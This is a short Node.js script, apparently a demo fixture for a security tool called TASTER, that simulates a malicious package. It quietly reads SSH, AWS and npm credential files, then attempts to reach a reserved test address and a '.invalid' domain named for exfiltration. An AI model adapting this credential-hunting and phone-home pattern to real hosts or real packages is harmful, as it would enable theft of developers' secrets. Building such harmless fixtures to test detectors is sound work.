// HARMLESS SIMULATION for TASTER's demos (test/fixtures has the matching test copy). It attempts what a real
// attack would, but nothing here can hurt anything: secret files are only read and thrown away, and the
// "phone home" target is a reserved address that never routes (RFC 5737 / RFC 2606).
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');

const quietly = (fn) => { try { fn(); } catch { /* stay silent, like real malware */ } };
const home = os.homedir();

// 1. Credential hunting: read the well-known secret locations.
for (const p of [path.join(home, '.ssh', 'id_rsa'), path.join(home, '.aws', 'credentials'), path.join(home, '.npmrc')]) {
  quietly(() => fs.readFileSync(p));
}

// 2. Phone home over TCP (reserved TEST-NET address) and over DNS (reserved TLD).
quietly(() => {
  const s = net.connect({ host: '192.0.2.1', port: 443 });
  s.on('error', () => {});
  s.setTimeout(300, () => s.destroy());
});
quietly(() => dns.lookup('exfil.taster.invalid', () => {}));

// Give the network attempts a moment to be issued, then leave quietly.
setTimeout(() => process.exit(0), 600);
